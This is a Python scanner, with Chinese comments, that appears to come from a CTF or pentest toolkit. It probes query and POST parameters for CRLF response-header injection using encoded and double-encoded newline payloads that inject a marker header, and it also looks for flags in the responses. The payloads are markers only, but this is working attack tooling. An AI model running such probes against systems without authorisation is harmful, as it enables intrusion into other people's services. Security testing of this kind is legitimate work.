#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""crlf_scan.py —— CRLF 响应头注入扫描（%0d%0a / 双重编码）。

向查询参数（或 POST 表单字段）投递换行载荷，检查不跟随 3xx 的响应头/响应体：
  - 出现注入的标记头 X-Injected: W7XK 或正文中的注入头行
  - 或响应中出现 flag（带 X-Boss 等业务载荷时）
"""
import os
import sys
import urllib.parse

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from wc import *  # noqa: F401,F403

MARKER = "W7XK"
CRLF_PAYLOADS = [
    ("%0d%0aX-Injected", "%0d%0aX-Injected: " + MARKER),
    ("\\r\\nX-Injected", "\r\nX-Injected: " + MARKER),
    ("双重编码 %250d%250a", "%250d%250aX-Injected: " + MARKER),
    ("%0d%0aX-Boss+Injected", "%0d%0aX-Boss: 1%0d%0aX-Injected: " + MARKER),
]


def _injected(headers, text):
    for k, v in (headers or {}).items():
        if "injected" in k.lower() or MARKER in str(v):
            return "%s: %s" % (k, v)
    if ("X-Injected:" in (text or "")) or MARKER in (text or ""):
        return "响应体出现注入标记"
    return ""


def main():
    ap = common_parser("CRLF 响应头注入扫描：投递 %0d%0a 载荷检查响应头/响应体")
    ap.add_argument("--method", default="GET", choices=["GET", "POST"], help="默认 GET")
    ap.add_argument("--data", default="", help="POST 表单数据")
    ap.add_argument("--payload", default="", help="自定义 CRLF payload（非空只测它）")
    ap.add_argument("--all-params", action="store_true", help="测试 URL 中全部参数")
    a = ap.parse_args()
    hd = headers_from(a)
    rows = []

    pairs = urllib.parse.parse_qsl(urllib.parse.urlsplit(a.url).query, keep_blank_values=True)
    if a.all_params and len(pairs) > 1:
        params = [k for k, _ in pairs]
    else:
        params = [pick_param(a.url, a.param) or (pairs[0][0] if pairs else "next")]
    probes = [("自定义 payload", a.payload.strip())] if a.payload.strip() else CRLF_PAYLOADS

    for param in params:
        base_url = build_url(a.url, param, base_value(a.url, param) or "/")
        st0, text0, hdrs0, _ = request_noredirect(base_url, "GET", None, hd, a.timeout)
        base_hit = _injected(hdrs0, text0)
        base_flags = set(find_flags_in_headers(hdrs0) + find_flags(text0))
        for name, pl in probes:
            req_url = build_url(a.url, param, pl)
            st, text, hdrs, _ = request_noredirect(req_url, "GET", None, hd, a.timeout)
            if st == 0:
                continue
            ev = _injected(hdrs, text)
            flags = [f for f in (find_flags_in_headers(hdrs) + find_flags(text)) if f not in base_flags]
            if ev and (ev != base_hit or flags):
                row = {"level": "high", "cat": "crlf", "name": "CRLF 响应头注入（%s）" % name,
                       "param": param, "payload": pl,
                       "evidence": "HTTP %d；%s" % (st, ev)}
                if flags:
                    row["flag"] = flags[0]
                    row["evidence"] += "；命中 %s" % flags[0]
                rows.append(row)
                break
            if flags:
                row = {"level": "high", "cat": "crlf", "name": "CRLF 注入命中 flag（%s）" % name,
                       "param": param, "payload": pl, "flag": flags[0],
                       "evidence": "HTTP %d；命中 %s" % (st, flags[0])}
                rows.append(row)
                break
        if a.method == "POST" and a.data:
            form0 = urllib.parse.parse_qsl(a.data, keep_blank_values=True)
            hform = dict(hd)
            hform.setdefault("Content-Type", "application/x-www-form-urlencoded")
            for name, pl in probes:
                out = [(k, pl if k == param else v) for k, v in form0] or [(param, pl)]
                st, text, hdrs, _ = request_noredirect(a.url, "POST", urllib.parse.urlencode(out), hform, a.timeout)
                if st == 0:
                    continue
                ev = _injected(hdrs, text)
                flags = [f for f in (find_flags_in_headers(hdrs) + find_flags(text)) if f not in base_flags]
                if (ev and ev != base_hit) or flags:
                    row = {"level": "high", "cat": "crlf", "name": "CRLF 响应头注入（POST %s）" % name,
                           "param": param, "payload": pl,
                           "evidence": "HTTP %d；%s" % (st, ev or ("命中 " + flags[0]))}
                    if flags:
                        row["flag"] = flags[0]
                    rows.append(row)
                    break

    write_scan(a, rows)
    return 0


if __name__ == "__main__":
    sys.exit(main())
